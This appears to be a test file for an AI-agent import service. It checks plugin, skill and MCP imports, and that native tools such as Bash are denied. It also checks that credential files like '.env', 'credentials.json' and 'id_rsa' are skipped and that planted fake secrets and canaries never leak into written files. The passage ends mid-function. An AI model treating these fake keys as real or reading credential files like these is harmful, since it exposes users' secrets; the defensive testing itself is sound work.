import { cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, relative } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import type { AgentAdapter, AgentSession, McpLaunch } from '@halfdesk/agents';
import { IMPORTER_VERSION } from '@halfdesk/importer';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js';
import type { ActionResult, AgentEvent, ImportInfo, McpServer, RunInfo, SuiteDetail, SuiteSetup, RequestAnswer } from '@halfdesk/types';
import { DevLogEntry, type DashboardInfo, type DevStatus } from '@halfdesk/types';
import { exec } from 'dugite';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { CallOrigin } from '../context';
import { resolveServer } from '../env/mcp-test';
import { rememberKeys, type Keychain } from '../keychain';
import { ensureGitEnvironment, gitEnvironment } from '../suites/checkpoints';
import { openSuiteStore } from '../suites/store';
import { createService } from '../service';
import { defaultSettings, type Settings, type SettingsStore } from '../settings';
import { createConnect } from './connect';
import { parseGithubUrl, PUBLIC_ONLY } from './github';

const FIXTURES = fileURLToPath(new URL('../../../../packages/importer/fixtures', import.meta.url));
const CANARY = 'halfdesk-canary-7Q2';

/** What the fake import agent does: the drafts it submits (from the baseline in its prompt), and native requests it makes. */
interface Script {
  submits?: (baseline: Record<string, unknown>) => Array<Record<string, unknown>>;
  hang?: boolean;
  /** Permission requests the agent sends, by tool name; the answers land in `answers`. */
  asks?: string[];
  answers: Array<{ toolName: string; answer: RequestAnswer }>;
  replies: string[];
  /** Every prompt the agent was sent. */
  prompts: string[];
  closed: number;
}

const newScript = (extra: Partial<Script> = {}): Script => ({ answers: [], replies: [], prompts: [], closed: 0, ...extra });

async function bridgeClient(launch: McpLaunch) {
  if (launch.type !== 'http') throw new Error('Expected the http bridge.');
  const client = new Client({ name: 'fake-importer', version: '0' });
  await client.connect(new StreamableHTTPClientTransport(new URL(launch.url), { requestInit: { headers: launch.headers } }));
  return {
    call: async (name: string, args: object) => {
      const result = (await client.callTool({ name, arguments: args as Record<string, unknown> })) as { content: Array<{ text: string }> };
      return result.content[0]?.text ?? '';
    },
    close: () => client.close(),
  };
}

/** A scripted import agent: it lists and reads the source, asks for native tools, then submits drafts through the bridge. */
function fakeAdapter(script: Script): AgentAdapter {
  return {
    id: 'claude',
    name: 'Fake Claude',
    detect: async () => ({ installed: true, path: 'fake', version: '1', source: 'user' as const }),
    inspect: async () => ({ auth: { state: 'signedIn', method: null, plan: null }, providers: [], usage: null, models: [] }),
    defaultTiers: () => ({ strong: 'big', standard: 'mid', fast: 'small' }),
    installScript: () => null,
    signInScript: () => null,
    async start(_detection, options): Promise<AgentSession> {
      expect(options).toMatchObject({ mode: 'manual', persist: false, shell: false });
      expect(options.hooks).toBeUndefined();
      expect(options.env).toBeUndefined();
      expect(options.mcpServers?.map((server) => server.name)).toEqual(['halfdesk']);
      const listeners = new Set<(event: AgentEvent) => void>();
      const emit = (event: AgentEvent) => listeners.forEach((listener) => listener(event));
      const pending = new Map<string, (answer: RequestAnswer) => void>();
      let endTurn: (() => void) | null = null;
      let closed = false;
      return {
        agentId: 'claude',
        sessionId: null,
        onEvent(listener) {
          listeners.add(listener);
          return () => listeners.delete(listener);
        },
        prompt(text) {
          script.prompts.push(text);
          return new Promise<void>((resolve) => {
            endTurn = resolve;
            if (script.hang) return;
            void (async () => {
              const client = await bridgeClient(options.mcpServers![0]!);
              script.replies.push(await client.call('source_list', {}));
              for (const [index, toolName] of (script.asks ?? []).entries()) {
                const answered = new Promise<RequestAnswer>((done) => pending.set(`r${index}`, done));
                emit({ type: 'permission', requestId: `r${index}`, toolName, kind: 'execute', title: `Use ${toolName}`, detail: null, paths: [] });
                script.answers.push({ toolName, answer: await answered });
              }
              const baseline = JSON.parse(/## Baseline draft\n\n```json\n([\s\S]*?)\n```/.exec(text)?.[1] ?? '{}') as Record<string, unknown>;
              for (const draft of script.submits?.(baseline) ?? [baseline]) script.replies.push(await client.call('import_submit', draft));
              await client.close();
              emit({ type: 'usage', inputTokens: 1000, outputTokens: 50, costUsd: 0.02 });
              emit({ type: 'text', delta: 'DONE' });
              emit({ type: 'turnEnd', status: 'completed', error: null });
              endTurn?.();
            })();
          });
        },
        answer: async (requestId, answer) => pending.get(requestId)?.(answer),
        setMode: async () => {},
        interrupt: async () => {},
        close: async () => {
          if (closed) return;
          closed = true;
          script.closed += 1;
          emit({ type: 'turnEnd', status: 'interrupted', error: null });
          endTurn?.();
          emit({ type: 'exit', code: 0 });
        },
      };
    },
  };
}

function memorySettings(keys: string[] = [], mcpServers: McpServer[] = []): SettingsStore {
  let current: Settings = { ...defaultSettings(), keys: keys.map((name) => ({ name, label: null, updatedAt: 1 })), mcpServers };
  return { get: () => current, update: async (change) => (current = change(current)) };
}

const noKeys: Keychain = { get: async () => null, set: async () => {}, delete: async () => {} };

let base: string;
beforeEach(() => {
  base = mkdtempSync(join(tmpdir(), 'dash-imports-'));
});
afterEach(() => {
  rmSync(base, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
});

function open(script: Script, keys: string[] = [], fetchImpl?: typeof fetch, extra: { settings?: SettingsStore; keychain?: Keychain } = {}) {
  const events: string[] = [];
  const settings = extra.settings ?? memorySettings(keys);
  const service = createService({
    onShutdown: () => {},
    emit: (event) => events.push(JSON.stringify(event)),
    dataDir: join(base, 'data'),
    suitesDir: join(base, 'suites'),
    settings,
    keychain: extra.keychain ?? noKeys,
    launchTerminal: async (command) => ({ started: false, command, error: 'test' }),
    adapters: () => [fakeAdapter(script)],
    importOptions: { fetch: { githubBase: pathToFileURL(join(base, 'gh')).href.replace(/\/$/, ''), ...(fetchImpl ? { fetchImpl } : {}) }, timeoutMs: 30_000 },
  });
  let id = 0;
  async function call<T>(method: string, params: unknown): Promise<T> {
    const response = await service.dispatch({ type: 'request', id: ++id, method, params });
    if (!response?.ok) throw new Error(response ? response.error.message : 'no response');
    return response.result as T;
  }
  async function until(importId: string, check: (info: ImportInfo) => boolean): Promise<ImportInfo> {
    for (let i = 0; i < 1000; i++) {
      const info = await call<ImportInfo>('imports.get', { importId });
      if (check(info)) return info;
      await new Promise((resolve) => setTimeout(resolve, 20));
    }
    throw new Error(`Import ${importId} never got there: ${JSON.stringify((await call<ImportInfo>('imports.get', { importId })).progress)}`);
  }
  const settled = (importId: string) => until(importId, (info) => !['fetching', 'reading', 'importing', 'building'].includes(info.status));
  return { service, call, until, settled, events, settings };
}

/** A copy of a fixture's source in the test folder, so tests can change it. */
function sourceCopy(fixture: string, source: string): string {
  const to = join(base, 'sources', source);
  cpSync(join(FIXTURES, fixture, source), to, { recursive: true });
  return to;
}

/** A local repository standing in for github.com/<name>, holding what `fill` writes. `commit` commits all of it and gives the id. */
async function githubRepo(name: string, fill: (repo: string) => void): Promise<{ repo: string; commit: () => Promise<string> }> {
  const repo = join(base, 'gh', `${name}.git`);
  mkdirSync(repo, { recursive: true });
  fill(repo);
  const dataDir = join(base, 'data');
  ensureGitEnvironment(dataDir);
  const git = async (...args: string[]) => {
    const result = await exec(args, repo, { env: gitEnvironment(dataDir) });
    if (result.exitCode !== 0) throw new Error(result.stderr);
    return result.stdout.trim();
  };
  await git('init', '--quiet', '--initial-branch=main');
  const commit = async () => {
    await git('add', '--all');
    await git('commit', '--quiet', '-m', 'files');
    return git('rev-parse', 'HEAD');
  };
  return { repo, commit };
}

function allFiles(dir: string): string[] {
  if (!existsSync(dir)) return [];
  return readdirSync(dir, { recursive: true, withFileTypes: true })
    .filter((entry) => entry.isFile())
    .map((entry) => join(entry.parentPath, entry.name));
}

describe('imports', () => {
  it('imports a plugin through the bridge, denies native tools, accepts it and shows its source and declares', async () => {
    const script = newScript({
      asks: ['Bash', 'mcp__halfdesk__source_read'],
      // A first draft the check refuses, then the baseline.
      submits: (baseline) => [{ ...baseline, agents: [{ name: 'bad name!', instructions: 'x' }] }, baseline],
    });
    const { call, settled, service } = open(script, ['TRACKER_TOKEN']);
    const started = await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: sourceCopy('claude-plugin', 'changelog-kit') } });
    const ready = await settled(started.id);
    expect(ready.error).toBeNull();
    expect(ready.status).toBe('ready');
    expect(ready.kind).toBe('claudePlugin');
    expect(ready.agentId).toBe('claude');
    expect(ready.usage?.costUsd).toBe(0.02);
    expect(ready.progress).toEqual(expect.arrayContaining(['Listed the source files.', 'Skipped “Use Bash”: the import only reads the safe copy.', 'The draft was accepted, and the suite is built.']));
    expect(ready.progress.some((line) => /^The draft had \d+ problems? to fix\.$/.test(line))).toBe(true);
    expect(script.answers).toEqual([
      { toolName: 'Bash', answer: expect.objectContaining({ type: 'permission', decision: 'deny' }) },
      { toolName: 'mcp__halfdesk__source_read', answer: { type: 'permission', decision: 'allow' } },
    ]);
    expect(script.replies[1]).toMatch(/problems\. Fix them/);
    expect(script.replies[2]).toMatch(/^Accepted/);
    expect(script.replies.join('\n')).not.toContain(base);
    expect(script.closed).toBe(1);
    expect(ready.review?.scripts.some((item) => item.kind === 'hook')).toBe(true);
    expect(ready.review?.keys.find((key) => key.name === 'TRACKER_TOKEN')?.stored).toBe(true);

    const file = await call<{ text: string }>('imports.file', { importId: ready.id, path: 'suite.yaml' });
    expect(file.text).toContain('name: Changelog kit');

    const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual', name: 'My changelog' });
    expect(suite.name).toBe('My changelog');
    expect(suite.source).toMatchObject({ kind: 'claudePlugin', ref: null, plugin: null, updatedAt: null, canUndoUpdate: false });
    expect(suite.declares.keys.map((key) => key.name)).toEqual(['TRACKER_TOKEN']);
    expect(suite.declares.hooks).toHaveLength(1);
    expect(suite.folder.startsWith(join(base, 'suites'))).toBe(true);
    expect(existsSync(join(base, 'data', 'imports', ready.id, 'src'))).toBe(false);
    expect((await call<ImportInfo>('imports.get', { importId: ready.id })).status).toBe('accepted');

    // The same-named stored key was bound at accept; the setup field keeps its default.
    const setup = await call<SuiteSetup>('suites.setup', { suiteId: suite.id });
    expect(setup.keys).toEqual([expect.objectContaining({ name: 'TRACKER_TOKEN', boundTo: 'TRACKER_TOKEN', stored: true })]);
    expect(setup.complete).toBe(true);
    const saved = await call<SuiteSetup>('suites.setSetup', { suiteId: suite.id, values: { style: 'plain' }, keys: { TRACKER_TOKEN: null } });
    expect(saved).toMatchObject({ values: { style: 'plain' }, complete: false });
    await expect(call('suites.setSetup', { suiteId: suite.id, values: { style: 'loud' }, keys: {} })).rejects.toThrow(/Style/);
    await expect(call('suites.setSetup', { suiteId: suite.id, values: {}, keys: { TRACKER_TOKEN: 'NOPE' } })).rejects.toThrow(/NOPE/);
    await service.closeAll();
  });

  it('never runs the safety kit, and its canary reaches no file the app writes', async () => {
    const kit = sourceCopy('safety', 'kit');
    writeFileSync(join(kit, '.env'), `CANARY_SECRET=${CANARY}\n`);
    const script = newScript();
    const { call, settled, service } = open(script);
    const started = await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: kit } });
    const ready = await settled(started.id);
    expect(ready.status).toBe('ready');
    expect(ready.review?.skipped.map((item) => item.path)).toEqual(expect.arrayContaining(['.env', 'credentials.json', 'id_rsa']));
    await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual' });
    await service.closeAll();

    const written = [...allFiles(join(base, 'data')), ...allFiles(join(base, 'suites'))];
    for (const path of written) {
      const text = readFileSync(path).toString('latin1');
      for (const secret of [CANARY, 'halfdesk-fake-cred-3M8', 'halfdesk-fake-key-5T1', 'example-value-9K4', 'sk-test-FAKEFAKEFAKE0000000000000000']) {
        expect(text.includes(secret), `${secret} in ${relative(base, path)}`).toBe(false);
      }
    }
    expect(script.replies.join('\n')).not.toContain(CANARY);
    expect(allFiles(base).filter((path) => /MARKER-.*\.txt$/.test(path))).toEqual([]);
  });

  it('keeps a literal key in pasted MCP config out of the import, its events and its files', async () => {
    const secret = 'sk-test-PASTEDPASTED0000000000000000';
    const events: string[] = [];
    const script = newScript();
    const service = createService({
      onShutdown: () => {},
      emit: (event) => events.push(JSON.stringify(event)),
      dataDir: join(base, 'data'),
      suitesDir: join(base, 'suites'),
      settings: memorySettings(),
      keychain: noKeys,
      launchTerminal: async (command) => ({ started: false, command, error: 'test' }),
      adapters: () => [fakeAdapter(script)],
    });
    const text = JSON.stringify({ mcpServers: { weather: { type: 'http', url: 'https://mcp.weather.example.com/mcp', headers: { Authorization: `Bearer ${secret}` } } } });
    const response = await service.dispatch({ type: 'request', id: 1, method: 'imports.start', params: { intent: 'convert', source: { type: 'mcpConfig', text } } });
    if (!response?.ok) throw new Error('start failed');
    const id = (response.result as ImportInfo).id;
    let info = response.result as ImportInfo;
    for (let i = 0; i < 500 && info.status !== 'ready' && info.status !== 'failed'; i++) {
      await new Promise((resolve) => setTimeout(resolve, 20));
      const next = await service.dispatch({ type: 'request', id: 2 + i, method: 'imports.get', params: { importId: id } });
      info = (next as { result: ImportInfo }).result;
    }
    expect(info.status).toBe('ready');
    expect(info.review?.secretsRemoved).toEqual([{ path: '.mcp.json', name: 'WEATHER_AUTHORIZATION' }]);
    expect(JSON.stringify(info)).not.toContain(secret);
    expect(events.join('\n')).not.toContain(secret);
    for (const path of allFiles(join(base, 'data'))) expect(readFileSync(path, 'utf8').includes(secret), path).toBe(false);
    await service.closeAll();
  });

  it('answers "up to date" for an unchanged source, merges a changed one with a local edit and a clash, and undoes it', { timeout: 60_000 }, async () => {
    const source = sourceCopy('halfdesk-suite', 'tea-notes');
    const script = newScript();
    const { call, settled, service } = open(script);
    const first = await settled((await call<ImportInfo>('imports.start', { source: { type: 'folder', path: source } })).id);
    expect(first.status).toBe('ready');
    expect(first.agentId).toBeNull();
    const suite = await call<SuiteDetail>('imports.accept', { importId: first.id, mode: 'manual', name: 'My tea notes' });
    expect(suite.name).toBe('My tea notes');

    const same = await settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id);
    expect(same.status).toBe('upToDate');

    // The source changes one file, adds one and changes AGENTS.md; locally, draft.md and the same AGENTS.md line change.
    const original = readFileSync(join(suite.folder, 'agents', 'research.md'), 'utf8');
    writeFileSync(join(source, 'agents', 'research.md'), original.replace('five facts', 'seven facts'));
    mkdirSync(join(source, 'skills', 'sources'), { recursive: true });
    writeFileSync(join(source, 'skills', 'sources', 'SKILL.md'), '---\nname: sources\ndescription: Cite well.\n---\nCite every source.\n');
    writeFileSync(join(source, 'AGENTS.md'), readFileSync(join(source, 'AGENTS.md'), 'utf8').replace('Follow the house-style skill.', 'Follow the style guide.'));
    writeFileSync(join(suite.folder, 'AGENTS.md'), readFileSync(join(suite.folder, 'AGENTS.md'), 'utf8').replace('Follow the house-style skill.', 'Follow our own style.'));
    const draft = readFileSync(join(suite.folder, 'agents', 'draft.md'), 'utf8');
    writeFileSync(join(suite.folder, 'agents', 'draft.md'), `${draft}\nKeep it warm.\n`);

    const update = await settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id);
    expect(update.status).toBe('ready');
    expect(update.review?.merge).toEqual({ updated: ['agents/research.md'], added: ['skills/sources/SKILL.md'], removed: [], clashes: ['AGENTS.md'] });
    const updated = await call<SuiteDetail>('imports.accept', { importId: update.id, mode: 'manual' });
    expect(readFileSync(join(suite.folder, 'agents', 'research.md'), 'utf8')).toContain('seven facts');
    expect(readFileSync(join(suite.folder, 'agents', 'draft.md'), 'utf8')).toContain('Keep it warm.');
    expect(readFileSync(join(suite.folder, 'AGENTS.md'), 'utf8')).toContain('Follow our own style.');
    expect(existsSync(join(suite.folder, '.claude', 'skills', 'sources', 'SKILL.md'))).toBe(true);
    expect(updated.source).toMatchObject({ canUndoUpdate: true });
    // The rename at accept is the user's edit: the update keeps it.
    expect(updated.name).toBe('My tea notes');
    expect(updated.source?.updatedAt).not.toBeNull();
    expect(updated.declares.skills.map((skill) => skill.name)).toEqual(['house-style', 'sources']);

    // Unchanged since the update: up to date again.
    expect((await settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id)).status).toBe('upToDate');

    const undone = await call<SuiteDetail>('suites.undoUpdate', { suiteId: suite.id });
    expect(undone.source).toMatchObject({ canUndoUpdate: false, updatedAt: null });
    expect(readFileSync(join(suite.folder, 'agents', 'research.md'), 'utf8')).toBe(original);
    expect(existsSync(join(suite.folder, 'skills', 'sources', 'SKILL.md'))).toBe(false);
    expect(readFileSync(join(suite.folder, 'agents', 'draft.md'), 'utf8')).toContain('Keep it warm.');
    await expect(call('suites.undoUpdate', { suiteId: suite.id })).rejects.toThrow(/no update/);
    await service.closeAll();
  });

  it('clones a public GitHub URL with a path, and refuses URLs that are not public github.com repos', async () => {
    const kit = await githubRepo('acme/kit', (repo) => cpSync(join(FIXTURES, 'skill', 'word-count'), join(repo, 'skills', 'word-count'), { recursive: true }));
    const sha = await kit.commit();

    const { call, settled, service } = open(newScript());
    const started = await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'github', url: 'https://github.com/acme/kit/tree/main/skills/word-count' } });
    const ready = await settled(started.id);
    expect(ready.error).toBeNull();
    expect(ready.kind).toBe('skill');
    expect(ready.progress).toEqual(expect.arrayContaining([`Read commit ${sha.slice(0, 12)}.`]));
    expect(existsSync(join(base, 'data', 'imports', ready.id, 'c'))).toBe(false);
    const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual' });
    expect(suite.source).toMatchObject({ kind: 'skill', ref: sha, label: 'https://github.com/acme/kit/tree/main/skills/word-count' });

    const missing = await settled((await call<ImportInfo>('imports.start', { source: { type: 'github', url: 'https://github.com/acme/nope' } })).id);
    expect(missing.status).toBe('failed');
    // A mistyped path on this computer is refused at once, and leaves no failed import behind.
    const before = (await call<ImportInfo[]>('imports.list', {})).length;
    await expect(call('imports.start', { source: { type: 'folder', path: join(base, 'no-such-folder') } })).rejects.toThrow(/^There's no folder at /);
    expect(await call<ImportInfo[]>('imports.list', {})).toHaveLength(before);
    for (const url of ['https://gitlab.com/a/b', 'https://user:pw@github.com/a/b', 'https://github.com/a/b/tree/-x', 'https://github.com/a/b/blob/main/../x', 'http://github.com/a/b']) {
      expect(() => parseGithubUrl(url), url).toThrow();
    }
    expect(parseGithubUrl(`https://github.com/o/r/tree/${sha}`)).toEqual({ owner: 'o', repo: 'r', ref: sha, path: null, blob: false });
    expect(PUBLIC_ONLY).toMatch(/Public GitHub repos only/);
    await service.closeAll();
  });

  it("imports a project's suite/ at once from its main folder or repo, updates it from there, and says what's wrong when it doesn't load", { timeout: 60_000 }, async () => {
    // What `halfdesk new` makes, and our own suites' repos: the coding agent's files on top, the suite in `suite/`.
    const fill = (top: string) => {
      cpSync(join(FIXTURES, 'halfdesk-suite', 'tea-notes'), join(top, 'suite'), { recursive: true });
      writeFileSync(join(top, 'AGENTS.md'), '# The project\nFor the coding agent.\n');
      writeFileSync(join(top, 'package.json'), '{ "private": true }\n');
    };
    const folder = join(base, 'sources', 'tea');
    mkdirSync(folder, { recursive: true });
    fill(folder);
    const github = await githubRepo('acme/tea', fill);
    await github.commit();

    const script = newScript();
    const { call, settled, service } = open(script);
    for (const [source, top, commit] of [
      [{ type: 'folder', path: folder }, folder, async () => ''],
      [{ type: 'github', url: 'https://github.com/acme/tea' }, github.repo, github.commit],
    ] as const) {
      const ready = await settled((await call<ImportInfo>('imports.start', { source })).id);
      expect(ready, source.type).toMatchObject({ status: 'ready', kind: 'suite', agentId: null, error: null });
      expect(ready.label.endsWith(' · suite/'), ready.label).toBe(true);
      expect(ready.review!.notes, source.type).toContainEqual(expect.stringContaining("the project's suite/ folder"));
      expect(ready.review!.files.map((file) => file.path), source.type).not.toContain('package.json');
      const suite = await call<SuiteDetail>('imports.accept', { importId: ready.id, mode: 'manual' });
      expect(suite.source?.label, source.type).toBe(ready.label);

      // Checking for updates reads the same folder again: only its changes count.
      const update = async () => settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id);
      writeFileSync(join(top, 'AGENTS.md'), '# The project, changed\n');
      await commit();
      expect((await update()).status, source.type).toBe('upToDate');
      const manifest = readFileSync(join(top, 'suite', 'suite.yaml'), 'utf8');
      writeFileSync(join(top, 'suite', 'agents', 'extra.md'), '---\nname: extra\ndescription: One more.\n---\nHelp.\n');
      await commit();
      const changed = await update();
      expect(changed.review?.merge, source.type).toMatchObject({ added: ['agents/extra.md'], clashes: [] });
      await call('imports.discard', { importId: changed.id });
      writeFileSync(join(top, 'suite', 'suite.yaml'), `${manifest}\nactions: 4\n`);
      await commit();
      const broken = await update();
      expect(broken, source.type).toMatchObject({ status: 'failed', agentId: null });
      expect(broken.error, source.type).toMatch(/^This project keeps a Halfdesk suite in suite\/, and it doesn't load\.[\s\S]*\nsuite\/suite\.yaml/);
    }
    expect(script.prompts).toEqual([]);
    await service.closeAll();
  });

  it('never has an agent read a source from Import until asked to, and Skill to a suite imports a ready suite at once', { timeout: 60_000 }, async () => {
    const script = newScript();
    const { call, until, settled, service } = open(script);
    const start = (source: object, intent?: string) => call<ImportInfo>('imports.start', { source, ...(intent ? { intent } : {}) });
    const skill = { type: 'folder', path: sourceCopy('skill', 'word-count') };
    const suite = { type: 'folder', path: sourceCopy('halfdesk-suite', 'tea-notes') };

    // Import, given a skill: it says what it found and waits, whether or not the caller named a way.
    for (const intent of [undefined, 'import']) {
      const { id } = await start(skill, intent);
      const stopped = await until(id, (info) => info.status === 'needsAgent' || info.status === 'failed');
      expect(stopped).toMatchObject({ status: 'needsAgent', intent: 'import', kind: 'skill', agentId: null, endedAt: null });
      expect(stopped.progress.at(-1)).toBe("It's a skill, not a ready suite. No agent has read it.");
      expect(script.prompts).toEqual([]);
      if (!intent) await call('imports.discard', { importId: id });
      else {
        // "Turn it into a suite" carries on with the same source.
        expect((await call<ImportInfo>('imports.convert', { importId: id })).status).toBe('reading');
        await expect(call('imports.convert', { importId: id })).rejects.toThrow(/isn't waiting/);
        expect(await settled(id)).toMatchObject({ status: 'ready', intent: 'convert', kind: 'skill', agentId: 'claude' });
        expect(script.prompts).toHaveLength(1);
      }
    }

    // A marketplace says what it is before it asks which plugin.
    const market = await start({ type: 'folder', path: sourceCopy('claude-marketplace', 'notes-market') });
    expect(await until(market.id, (info) => info.status === 'needsAgent')).toMatchObject({ kind: 'claudeMarketplace', choices: [] });
    await call('imports.convert', { importId: market.id });
    expect((await until(market.id, (info) => info.status === 'choosing')).choices.length).toBeGreaterThan(1);
    await call('imports.discard', { importId: market.id });

    // A ready suite is imported at once from either.
    for (const intent of ['import', 'convert']) {
      expect(await settled((await start(suite, intent)).id), intent).toMatchObject({ status: 'ready', intent, kind: 'suite', agentId: null });
    }
    expect(script.prompts).toHaveLength(1);

    // A suite whose source is no suite any more: its update stops too, with no agent.
    const added = await call<SuiteDetail>('imports.accept', { importId: (await settled((await start(suite)).id)).id, mode: 'manual' });
    rmSync(join(suite.path, 'suite.yaml'));
    const update = await call<ImportInfo>('imports.update', { suiteId: added.id });
    expect((await until(update.id, (info) => info.status !== 'fetching' && info.status !== 'reading')).status).toBe('needsAgent');
    await call('imports.discard', { importId: update.id });
    expect(script.prompts).toHaveLength(1);
    await service.closeAll();
  });

  it('waits for a marketplace choice, refuses an unsupported one, and records the plugin', async () => {
    const { call, until, settled, service } = open(newScript());
    const started = await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: sourceCopy('claude-marketplace', 'notes-market') } });
    const choosing = await until(started.id, (info) => info.status === 'choosing' || info.status === 'failed');
    expect(choosing.choices.map((choice) => [choice.name, choice.supported])).toEqual([
      ['daily-notes', true],
      ['todo-list', true],
      ['npm-notes', false],
      ['local-tool', false],
      ['zipped-notes', false],
    ]);
    await expect(call('imports.choose', { importId: started.id, plugin: 'npm-notes' })).rejects.toThrow(/npm source/);
    await call('imports.choose', { importId: started.id, plugin: 'daily-notes' });
    const ready = await settled(started.id);
    expect(ready).toMatchObject({ status: 'ready', kind: 'claudeMarketplace' });
    expect(ready.label.endsWith(' · daily-notes')).toBe(true);
    const suite = await call<SuiteDetail>('imports.accept', { importId: started.id, mode: 'manual' });
    expect(suite.source).toMatchObject({ kind: 'claudeMarketplace', plugin: 'daily-notes' });
    expect(suite.declares.skills.map((skill) => skill.name)).toEqual(['daily-note']);
    // An update reuses the recorded plugin: no second choice.
    expect((await settled((await call<ImportInfo>('imports.update', { suiteId: suite.id })).id)).status).toBe('upToDate');
    await service.closeAll();
  });

  it('takes the only plugin of a one-plugin marketplace without asking', async () => {
    // last30days-skill's marketplace lists one plugin: "Choose a plugin" had one row.
    const source = join(base, 'sources', 'one-plugin-market');
    cpSync(join(FIXTURES, 'claude-marketplace', 'notes-market'), source, { recursive: true });
    const file = join(source, '.claude-plugin', 'marketplace.json');
    const market = JSON.parse(readFileSync(file, 'utf8')) as { plugins: Array<{ name: string }> };
    writeFileSync(file, JSON.stringify({ ...market, plugins: market.plugins.filter((plugin) => plugin.name === 'daily-notes') }));
    const { call, settled, service } = open(newScript());
    const ready = await settled((await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: source } })).id);
    expect(ready).toMatchObject({ status: 'ready', kind: 'claudeMarketplace', choices: [] });
    expect(ready.label.endsWith(' · daily-notes')).toBe(true);
    await service.closeAll();
  });

  it("imports an MCP server from the registry by its exact name", async () => {
    const server = JSON.parse(readFileSync(join(FIXTURES, 'mcp-server', 'registry', 'server.json'), 'utf8')) as Record<string, unknown>;
    const asked: string[] = [];
    const fakeFetch = (async (url: URL | string) => {
      asked.push(String(url));
      return new Response(JSON.stringify({ servers: [{ server: { ...server, name: 'com.example/weather-pro' } }, { server }] }), { status: 200 });
    }) as typeof fetch;
    const { call, settled, service } = open(newScript(), [], fakeFetch);
    const ready = await settled((await call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'mcpRegistry', name: 'com.example/weather' } })).id);
    expect(ready.error).toBeNull();
    expect(ready).toMatchObject({ status: 'ready', kind: 'mcpServer', label: 'com.example/weather' });
    expect(new URL(asked[0]!).searchParams.get('search')).toBe('com.example/weather');
    expect(ready.review?.mcpServers).toEqual([{ name: 'weather', type: 'http', target: 'https://mcp.weather.example.com/mcp', keys: ['WEATHER_TOKEN'] }]);
    await service.closeAll();
  });

  it('stops and deletes an import on discard, and fails unfinished imports after a restart', async () => {
    const script = newScript({ hang: true });
    const first = open(script);
    const started = await first.call<ImportInfo>('imports.start', { intent: 'convert', source: { type: 'folder', path: sourceCopy('claude-plugin', 'changelog-kit') } });
    await first.until(started.id, (info) => info.status === 'importing');

    // Another orchestrator on the same data folder, as after a crash: the import it finds unfinished has failed.
    const second = open(newScript());
    const after = await second.call<ImportInfo>('imports.get', { importId: started.id });
    expect(after).toMatchObject({ status: 'failed', error: 'The app restarted during the import.' });

    await first.call('imports.discard', { importId: started.id });
    expect(script.closed).toBe(1);
    expect(existsSync(join(base, 'data', 'imports', started.id))).toBe(false);
    await expect(first.call('imports.get', { importId: started.id })).rejects.toThrow(/no longer/);
    await first.service.closeAll();
    await second.service.closeAll();
  });
});

// ---- Import gaps: outside files, MCP needs, values from the source project, updates ---------------------------------

interface Workspace {
  testTime: { folders: string[]; files: Record<string, string> };
  canaries: string[];
  draft: Record<string, unknown> & { keys?: Array<Record<string, unknown>> };
}

const workspaceCase = (JSON.parse(readFileSync(join(FIXTURES, 'workspace-repo', 'expected.json'), 'utf8')) as { cases: Array<{ workspace: Workspace }> }).cases[0]!.workspace;
const FETCHER: McpServer = {
  id: 'srv-fetcher',
  name: 'fetcher',
  title: 'Fetcher',
  registryName: null,
  transport: { type: 'http', url: 'https://fetch.example.com/mcp', headers: {} },
  addedAt: 1,
};
const OUTSIDE = ['helpers/draft-check.mjs', 'helpers/lib/words.mjs', 'helpers/package.json', 'skills/chart-maker'];

/** The fixture's repo in the test folder, with the files git can't hold (its `.git`, `.env`, gitignored files). */
function workspace(): string {
  const root = join(base, 'ws');
  cpSync(join(FIXTURES, 'workspace-repo', 'studio'), join(root, 'studio'), { recursive: true });
  for (const folder of workspaceCase.testTime.folders) mkdirSync(join(root, folder), { recursive: true });
  for (const [path, text] of Object.entries(workspaceCase.testTime.files)) {
    mkdirSync(join(root, path, '..'), { recursive: true });
    // The .env as Windows editors save it.
    writeFileSync(join(root, path), path.endsWith('.env') ? text.replaceAll('\n', '\r\n') : text);
  }
  return join(root, 'studio', 'newsletter');
}

function memoryKeychain(): Keychain & { values: Map<string, string> } {
  const values = new Map<string, string>();
  return {
    values,
    get: async (name) => values.get(name) ?? null,
    set: async (name, value) => void values.set(name, value),
    delete: async (name) => void values.delete(name),
  };
}

/** The connect handlers on the same app data, the way the service wires them (it isn't wired in this build yet). */
function connectFor(service: ReturnType<typeof createService>, settings: SettingsStore, keychain: Keychain) {
  const dataDir = join(base, 'data');
  return createConnect({
    context: { dataDir, settings, keychain: rememberKeys(keychain), call: service.call },
    suites: {
      entry: (id) => openSuiteStore(dataDir).get(id),
      setSource: (id, source) => void openSuiteStore(dataDir).setSource(id, source),
    },
  });
}

type WithOrigin<P, R> = (params: P, origin?: CallOrigin) => Promise<R>;

/** Every file under `dir` holding one of the canaries, as `relative path: canary`. */
function canariesIn(dir: string): string[] {
  return allFiles(dir).flatMap((path) => {
    const text = readFileSync(path).toString('latin1');
    return workspaceCase.canaries.filter((canary) => text.includes(canary)).map((canary) => `${relative(base, path)}: ${canary}`);
  });
}

describe('import gaps', () => {
  async function importWorkspace(options: { draft?: Record<string, unknown>; keychain?: Keychain } = {}) {
    const source = workspace();
    const settings = memorySettings([], [FETCHER]);
    const script = newScript({ submits: () => [options.draft ?? workspaceCase.draft] });
